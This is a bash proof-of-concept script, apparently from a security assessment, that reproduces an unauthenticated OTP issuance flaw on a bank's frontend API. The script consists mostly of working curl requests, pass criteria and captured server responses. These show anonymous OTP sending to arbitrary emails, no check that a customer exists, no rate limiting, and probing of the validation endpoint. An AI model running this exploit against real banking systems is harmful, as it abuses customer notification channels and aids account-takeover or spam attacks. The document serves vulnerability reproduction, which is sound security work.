#!/usr/bin/env bash
# static.<bank> /api/otp/new 匿名 OTP 签发复现（Express 路由 -> 内部 OTP 服务）
# 前置：目标前端站公网可达；本机挂代理时必须 --noproxy '*'（否则会拿到代理页造成假 200）。
# 限速：请求间隔 >=2s，总量控制在 20 次以内（这是对真实客户通知通道的发信原语）。
# 用法：bash static_api_otp_new_unauth.sh https://static.example.com [probe@example.invalid] [id_persona]

set -u
HOST="${1:-https://static.example.com}"
EMAIL="${2:-probe-$(date +%s)@example.invalid}"
IDP="${3:-99999999}"
NEW="${HOST%/}/api/otp/new"
VAL="${HOST%/}/api/otp/validate"

jpost() {  # $1=url $2=json
  curl -sS --noproxy '*' -i -X POST "$1" \
    -H 'Accept: application/json' \
    -H 'Content-Type: application/json' \
    -d "$2"
  echo; echo '---'
}

echo '=== [0] 指纹：响应头应含 X-Powered-By: Express / ACAO * ==='
curl -sS --noproxy '*' -I "${HOST%/}/api/otp/new" ; echo '---'

echo '=== [1] 负控：空体 {}（预期 400，name=Custom Error: newOtp()，证明请求确实转发到内部 OTP 服务）==='
jpost "$NEW" '{}'

echo '=== [2] 最小验证：仅给可解析邮箱（预期 202 + id_notificacion/identificador/estado）==='
jpost "$NEW" "{\"email\":\"$EMAIL\"}"
sleep 2

echo '=== [3] 无存在性回查：带不存在的 id_persona（预期 202，且 id_persona 原样回显）==='
jpost "$NEW" "{\"email\":\"$EMAIL\",\"id_persona\":\"$IDP\"}"
sleep 2

echo '=== [4] 无频控/去重：同邮箱重发（预期 202，id_notificacion 与 identificador 均变化）==='
jpost "$NEW" "{\"email\":\"$EMAIL\"}"

echo '=== [5] 负控：邮箱格式非法（预期 400，同形 newOtp()）==='
jpost "$NEW" '{"email":"not-an-email"}'

echo '=== [6] 校验端点存在性：拿不准 token 时用 000000（预期 422，name=Custom Error: validateOtp()）==='
echo '提示：identificador 从步骤 2/3/4 的 202 响应里取，替换 <IDENT>。'
# jpost "$VAL" '{"id_persona":"'"$IDP"'","identificador":"<IDENT>","token":"000000"}'

echo
echo '判据（全部满足才算本条成立）：'
echo '  1) 空体 -> 400 且错误体出现 Custom Error: newOtp()（不是 Next 兜底 404/HTML）'
echo '  2) 合法邮箱 -> 202 {"id_notificacion":<int>,"identificador":"<uuid>","estado":"PENDIENTE_ENVIO"}'
echo '  3) 带不存在 id_persona -> 仍 202 且回显该 id_persona（服务端不回查客户存在性）'
echo '  4) 40s 内同邮箱重复 -> 仍 202 且 identificador 全新（该层无频控/去重）'
echo '  5) 非法邮箱 -> 400 同形 newOtp()（排除"通配 202"）'

# ---- 原始报文（实测 2026-11-08，task#3 / finding 426），HOST 已脱敏 ----
# [1] 空体
# POST /api/otp/new HTTP/1.1
# Host: static.example.com
# Accept: application/json
# Content-Type: application/json
#
# {}
# -> HTTP/1.1 400
# {"error":{"message":"La consulta para la generación del token de OTP retorno un código de error con status 400","name":"Custom Error: newOtp()"}}
#
# [2] 匿名签发
# POST /api/otp/new HTTP/1.1
# Host: static.example.com
# Accept: application/json
# Content-Type: application/json
#
# {"email":"zzq-probe-6f3a@example.invalid"}
# -> HTTP/1.1 202
# {"id_notificacion":575157657,"identificador":"2b1356f2-c4bd-4b5e-ba6b-a18bae3671a4","estado":"PENDIENTE_ENVIO"}
#
# [3] 任意 id_persona
# {"email":"zzq-probe-6f3a@example.invalid","id_persona":"99999999"}
# -> HTTP/1.1 202 (133B)
# {"id_notificacion":575157672,"id_persona":"99999999","identificador":"...","estado":"PENDIENTE_ENVIO"}
#
# [4] 40 秒内重发
# {"email":"zzq-probe-6f3a@example.invalid"}
# -> HTTP/1.1 202
# {"id_notificacion":575158130,"identificador":"2715feb1-246c-492c-ac8c-62aaf7413293","estado":"PENDIENTE_ENVIO"}
#
# [5] 校验端点（错误 token）
# POST /api/otp/validate
# {"id_persona":"99999999","identificador":"<IDENT>","token":"000000"}
# -> HTTP/1.1 422 (152B)
# {"error":{"message":"...status 422","name":"Custom Error: validateOtp()"}}